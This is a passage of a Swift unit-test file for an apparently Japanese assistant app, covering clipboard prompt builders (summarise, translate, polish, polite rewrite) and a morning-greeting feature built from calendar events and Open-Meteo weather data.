          !BubbleActionLogic.canReplace(current: m, with: tr)
          && BubbleActionLogic.canReplace(current: tr, with: .aiTransform(text: "次の変換"))
          && BubbleActionLogic.canReplace(current: tr, with: ai)
          && BubbleActionLogic.canReplace(current: tr, with: m)
          && BubbleActionLogic.canReplace(current: ai, with: tr))
}

// ---- Section 3: クリップボード文章の AI クイック依頼（ChatLogic） ----
do {
    check("sec3 モード名", ChatLogic.ClipboardPromptMode.summarize.title == "要約"
          && ChatLogic.ClipboardPromptMode.translate.title == "翻訳"
          && ChatLogic.ClipboardPromptMode.polish.title == "校正")
    check("sec3 空・空白・制御文字のみは nil",
          ChatLogic.clipboardPrompt(mode: .summarize, text: "") == nil
          && ChatLogic.clipboardPrompt(mode: .translate, text: "   \n\t  ") == nil
          && ChatLogic.clipboardPrompt(mode: .polish, text: "\u{0000}\u{202E}") == nil)
    let pSum = ChatLogic.clipboardPrompt(mode: .summarize, text: "  今日は晴れです。\r\n散歩しました。  ")
    check("sec3 要約プロンプト：前後空白除去・改行正規化・指示文を含む",
          pSum != nil && pSum!.contains("要約") && pSum!.hasSuffix("\n今日は晴れです。\n散歩しました。"), pSum ?? "nil")
    let pTr = ChatLogic.clipboardPrompt(mode: .translate, text: "Hello\tworld")
    check("sec3 翻訳プロンプト：タブ保持・指示文を含む",
          pTr != nil && pTr!.contains("翻訳") && pTr!.hasSuffix("\nHello\tworld"), pTr ?? "nil")
    let pPol = ChatLogic.clipboardPrompt(mode: .polish, text: "誤字\u{202E}チェック\u{0000}です")
    check("sec3 校正プロンプト：制御文字除去・指示文を含む",
          pPol != nil && pPol!.contains("言い換え") && pPol!.hasSuffix("\n誤字チェックです"), pPol ?? "nil")
    let longText = String(repeating: "あ", count: 3500)
    let pLong = ChatLogic.clipboardPrompt(mode: .summarize, text: longText)!
    let body = pLong.split(separator: "\n", maxSplits: 1).last.map(String.init) ?? ""
    check("sec3 長すぎる文章は \(ChatLogic.clipboardLimit) 文字で安全に切る",
          body.count == ChatLogic.clipboardLimit && body == String(repeating: "あ", count: ChatLogic.clipboardLimit), "len=\(body.count)")
    let hugeText = String(repeating: "x", count: 20_000)
    let pHuge = ChatLogic.clipboardPrompt(mode: .translate, text: hugeText)!
    let hugeBody = pHuge.split(separator: "\n", maxSplits: 1).last.map(String.init) ?? ""
    check("sec3 巨大な文章でも \(ChatLogic.clipboardLimit) 文字に収まる", hugeBody.count == ChatLogic.clipboardLimit, "len=\(hugeBody.count)")
    // Sec D: polite モード・transformPrompt
    check("secD 丁寧語モード名", ChatLogic.ClipboardPromptMode.polite.title == "丁寧語")
    let pPolite = ChatLogic.clipboardPrompt(mode: .polite, text: "これやっといて")
    check("secD clipboardPrompt polite モード",
          pPolite != nil && pPolite!.contains("丁寧") && pPolite!.hasSuffix("\nこれやっといて"), pPolite ?? "nil")
    check("secD transformPrompt 空・空白・制御文字のみは nil",
          ChatLogic.transformPrompt(mode: .polish, text: "") == nil
          && ChatLogic.transformPrompt(mode: .polite, text: " \n\t ") == nil
          && ChatLogic.transformPrompt(mode: .summarize, text: "\u{0000}\u{202E}") == nil)
    let tPol = ChatLogic.transformPrompt(mode: .polish, text: "  誤字\u{202E}なおす\r\nテスト  ")
    check("secD transformPrompt polish：140字制限・本文のみ指示・整形済み本文",
          tPol != nil && tPol!.contains("140文字") && tPol!.contains("本文だけ") && tPol!.hasSuffix("\n誤字なおす\nテスト"), tPol ?? "nil")
    let tPolite = ChatLogic.transformPrompt(mode: .polite, text: "明日までに送って")
    check("secD transformPrompt polite：丁寧語・140字制限・本文のみ指示",
          tPolite != nil && tPolite!.contains("丁寧") && tPolite!.contains("140文字") && tPolite!.hasSuffix("\n明日までに送って"), tPolite ?? "nil")
    let tSum = ChatLogic.transformPrompt(mode: .summarize, text: "長い説明文です")
    check("secD transformPrompt summarize：要約・140字制限",
          tSum != nil && tSum!.contains("要約") && tSum!.contains("140文字") && tSum!.hasSuffix("\n長い説明文です"), tSum ?? "nil")
    let tTr = ChatLogic.transformPrompt(mode: .translate, text: "Good morning")
    check("secD transformPrompt translate：翻訳・140字制限",
          tTr != nil && tTr!.contains("翻訳") && tTr!.contains("140文字") && tTr!.hasSuffix("\nGood morning"), tTr ?? "nil")
    let tLong = ChatLogic.transformPrompt(mode: .polish, text: String(repeating: "あ", count: 3500))!
    let tLongBody = tLong.split(separator: "\n", maxSplits: 1).last.map(String.init) ?? ""
    check("secD transformPrompt も \(ChatLogic.clipboardLimit) 文字で安全に切る", tLongBody.count == ChatLogic.clipboardLimit, "len=\(tLongBody.count)")
}


// ---- 案 20 朝のひとこと ----
do {
    var cal = Calendar(identifier: .gregorian); cal.timeZone = TimeZone(identifier: "Asia/Tokyo")!
    func d(_ day: Int, _ h: Int, _ mi: Int = 0) -> Date { cal.date(from: DateComponents(year: 2026, month: 12, day: day, hour: h, minute: mi))! }
    check("20 日の境は朝 4 時：3:59 は前の日", MorningLogic.dayKey(d(17, 3, 59), cal: cal) == "2026-12-16")
    check("20 日の境は朝 4 時：4:00 から新しい日", MorningLogic.dayKey(d(17, 4, 0), cal: cal) == "2026-12-17")
    check("20 日の境：夜 23:59 は同じ日", MorningLogic.dayKey(d(16, 23, 59), cal: cal) == "2026-12-16")
    let key = MorningLogic.dayKey(d(16, 9), cal: cal)
    check("20 今日もう言った：同じ日は言った", MorningLogic.alreadySaid(stored: key, now: d(16, 15), cal: cal) && MorningLogic.alreadySaid(stored: key, now: d(17, 3, 59), cal: cal))
    check("20 今日もう言った：朝 4 時を過ぎたらまた言える", !MorningLogic.alreadySaid(stored: key, now: d(17, 4, 0), cal: cal))
    check("20 今日もう言った：未記録・空は言っていない", !MorningLogic.alreadySaid(stored: nil, now: d(16, 9), cal: cal) && !MorningLogic.alreadySaid(stored: "", now: d(16, 9), cal: cal))
    let evs = [MorningLogic.Event(title: "夕方の会議", start: d(16, 17)), MorningLogic.Event(title: "朝会", start: d(16, 10)), MorningLogic.Event(title: "昼", start: d(16, 12, 30))]
    check("20 予定 3 件・最初は早い順", MorningLogic.sentence(hour: 9, events: evs, weather: nil, cal: cal) == "おはようございます。今日の予定は 3 件、最初は 10:00「朝会」です。", MorningLogic.sentence(hour: 9, events: evs, weather: nil, cal: cal) ?? "nil")
    check("20 予定 0 件", MorningLogic.sentence(hour: 9, events: [], weather: nil, cal: cal) == "おはようございます。今日は予定がありません。")
    // 昼以降は「これから」の数だと分かる言い方に（査読 A10）
    check("20 午後は「これからの予定」", MorningLogic.sentence(hour: 14, events: [evs[0], evs[2]], weather: nil, cal: cal) == "こんにちは。今日のこれからの予定は 2 件、最初は 12:30「昼」です。", MorningLogic.sentence(hour: 14, events: [evs[0], evs[2]], weather: nil, cal: cal) ?? "nil")
    check("20 午後で 0 件は「もう予定がありません」", MorningLogic.sentence(hour: 14, events: [], weather: nil, cal: cal) == "こんにちは。今日はもう予定がありません。")
    // すでに始まった予定は数えない・最初に言わない（朝会 10:00 は 10:30 には「最初」にならない）
    check("20 始まっていない予定だけを数える", MorningLogic.upcoming(evs, now: d(16, 10, 30)).map { $0.title } == ["昼", "夕方の会議"] && MorningLogic.upcoming(evs, now: d(16, 10, 0)).count == 3 && MorningLogic.upcoming(evs, now: d(16, 18)).isEmpty)
    check("20 カレンダーが使えない（nil）で天気もなければ置き換えない", MorningLogic.sentence(hour: 9, events: nil, weather: nil, cal: cal) == nil)
    check("20 カレンダーが使えなくても天気だけなら言う", MorningLogic.sentence(hour: 9, events: nil, weather: "晴れ、最高気温は 12 度", cal: cal) == "おはようございます。今日の天気は晴れ、最高気温は 12 度です。")
    check("20 予定と天気", MorningLogic.sentence(hour: 9, events: Array(evs.prefix(1)), weather: "晴れ、最高気温は 12 度", cal: cal) == "おはようございます。今日の予定は 1 件、最初は 17:00「夕方の会議」です。今日の天気は晴れ、最高気温は 12 度です。")
    check("20 天気が空文字なら足さない", MorningLogic.sentence(hour: 9, events: [], weather: "", cal: cal) == "おはようございます。今日は予定がありません。")
    check("20 タイトルは 20 文字まで・制御文字を除く", MorningLogic.sentence(hour: 9, events: [MorningLogic.Event(title: String(repeating: "あ", count: 30) + "\n", start: d(16, 9, 5))], weather: nil, cal: cal)!.contains("9:05「" + String(repeating: "あ", count: 20) + "」"))
    check("20 タイトルが空なら「予定」", MorningLogic.sentence(hour: 9, events: [MorningLogic.Event(title: " ", start: d(16, 9))], weather: nil, cal: cal)!.contains("9:00「予定」"))
    check("20 時間帯のあいさつ", MorningLogic.greeting(hour: 4) == "おはようございます。" && MorningLogic.greeting(hour: 10) == "おはようございます。" && MorningLogic.greeting(hour: 11) == "こんにちは。" && MorningLogic.greeting(hour: 16) == "こんにちは。" && MorningLogic.greeting(hour: 17) == "こんばんは。" && MorningLogic.greeting(hour: 2) == "こんばんは。")
    // 天気（取得は差し替え。ここでは本物に送らない）
    check("20 天気コード", WeatherLogic.codeJa(0) == "晴れ" && WeatherLogic.codeJa(3) == "くもり" && WeatherLogic.codeJa(63) == "雨" && WeatherLogic.codeJa(73) == "雪" && WeatherLogic.codeJa(95) == "雷雨" && WeatherLogic.codeJa(81) == "にわか雨")
    check("20 知らない天気コードは空", WeatherLogic.codeJa(1234) == "" && WeatherLogic.codeJa(-1) == "")
    check("20 天気の文", WeatherLogic.text(code: 0, max: 12.4) == "晴れ、最高気温は 12 度" && WeatherLogic.text(code: 63, max: -2.6) == "雨、最高気温は マイナス 3 度" && WeatherLogic.text(code: 3, max: 11.5) == "くもり、最高気温は 12 度")
    check("20 天気の文：0 度の前後（-0.4 は 0 度・-0.6 はマイナス 1 度）。「°」や「・」でつながない", WeatherLogic.text(code: 0, max: -0.4) == "晴れ、最高気温は 0 度" && WeatherLogic.text(code: 0, max: -0.6) == "晴れ、最高気温は マイナス 1 度"
          && !(WeatherLogic.text(code: 0, max: 12) ?? "").contains("°") && !(WeatherLogic.text(code: 0, max: 12) ?? "").contains("・"))
    check("20 天気の文：コード不明・気温が変なら nil", WeatherLogic.text(code: 999, max: 10) == nil && WeatherLogic.text(code: 0, max: .nan) == nil && WeatherLogic.text(code: 0, max: 200) == nil)
    let gu = WeatherLogic.geocodeURL(place: "東京")!
    let gq = URLComponents(url: gu, resolvingAgainstBaseURL: false)!
    check("20 地名の問い合わせ先は geocoding-api.open-meteo.com（https）", gu.scheme == "https" && gu.host == "geocoding-api.open-meteo.com" && gq.path == "/v1/search")
    check("20 地名の問い合わせは地名だけ（name 以外は件数・言語・形式）", Set((gq.queryItems ?? []).map { $0.name }) == ["name", "count", "language", "format"] && gq.queryItems!.first { $0.name == "name" }!.value == "東京")
    check("20 地名が空・長すぎるなら URL を作らない", WeatherLogic.geocodeURL(place: "  ") == nil && WeatherLogic.geocodeURL(place: String(repeating: "あ", count: 41)) == nil)
    // この問い合わせ先は「東京」「福岡」だけでは見つからない／別の土地に当たることがある（2026-12 実測）。市・都を付けた形を先に試す
    check("20 地名の候補：「東京」→ 東京市・東京都・東京", WeatherLogic.placeCandidates("東京") == ["東京市", "東京都", "東京"])
    check("20 地名の候補：市・区・都・県などで終わるならそのまま", WeatherLogic.placeCandidates("福岡市") == ["福岡市"] && WeatherLogic.placeCandidates("渋谷区") == ["渋谷区"] && WeatherLogic.placeCandidates("北海道") == ["北海道"] && WeatherLogic.placeCandidates("沖縄県") == ["沖縄県"])
    check("20 地名の候補：日本語でなければそのまま", WeatherLogic.placeCandidates("Tokyo") == ["Tokyo"] && WeatherLogic.placeCandidates(" ") == [])
    check("20 地名の候補：どれも 40 文字以内", WeatherLogic.placeCandidates(String(repeating: "あ", count: 40)).allSatisfy { $0.count <= 41 })
    let fu = WeatherLogic.forecastURL(lat: 35.6895, lon: 139.6917)!
    let fq = URLComponents(url: fu, resolvingAgainstBaseURL: false)!
    check("20 予報の問い合わせ先は api.open-meteo.com（https）・緯度経度と天気コード・最高気温だけ", fu.host == "api.open-meteo.com" && fu.scheme == "https" && fq.path == "/v1/forecast"
          && Set((fq.queryItems ?? []).map { $0.name }) == ["latitude", "longitude", "daily", "timezone", "forecast_days"], "\(fu)")
    check("20 緯度経度が範囲外なら URL を作らない", WeatherLogic.forecastURL(lat: 100, lon: 0) == nil && WeatherLogic.forecastURL(lat: 0, lon: 200) == nil)
    let geo = Data(#"{"results":[{"id":1850147,"name":"Tokyo","latitude":35.6895,"longitude":139.69171,"country":"Japan"}],"generationtime_ms":0.5}"#.utf8)
    let ll = WeatherLogic.parseGeocode(geo)
    check("20 地名の答えを読む", ll != nil && abs(ll!.lat - 35.6895) < 1e-6 && abs(ll!.lon - 139.69171) < 1e-6)
    check("20 地名の答えが空・壊れている・範囲外は nil", WeatherLogic.parseGeocode(Data(#"{"generationtime_ms":0.2}"#.utf8)) == nil && WeatherLogic.parseGeocode(Data("{ x".utf8)) == nil
          && WeatherLogic.parseGeocode(Data(#"{"results":[]}"#.utf8)) == nil && WeatherLogic.parseGeocode(Data(#"{"results":[{"latitude":999,"longitude":1}]}"#.utf8)) == nil)
    let fc = Data(#"{"latitude":35.7,"longitude":139.7,"daily":{"time":["2026-12-16"],"weather_code":[0],"temperature_2m_max":[12.3]}}"#.utf8)
    let w = WeatherLogic.parseForecast(fc)
    check("20 予報の答えを読む", w != nil && w!.code == 0 && abs(w!.max - 12.3) < 1e-9)
    check("20 予報の答えが壊れている・欠けているなら nil", WeatherLogic.parseForecast(Data("[]".utf8)) == nil && WeatherLogic.parseForecast(Data(#"{"daily":{"weather_code":[]}}"#.utf8)) == nil
          && WeatherLogic.parseForecast(Data(#"{"daily":{"weather_code":[1],"temperature_2m_max":[null]}}"#.utf8)) == nil)
    check("20 出典の文", WeatherLogic.credit == "天気: Open-Meteo.com（CC BY 4.0）" && WeatherLogic.sendNotice == "地名を天気のサービスに送ります")
}

// ---- 末尾：結果 ----
print("\(ok) 件 OK / \(ng) 件 NG")
exit(ng == 0 ? 0 : 1)
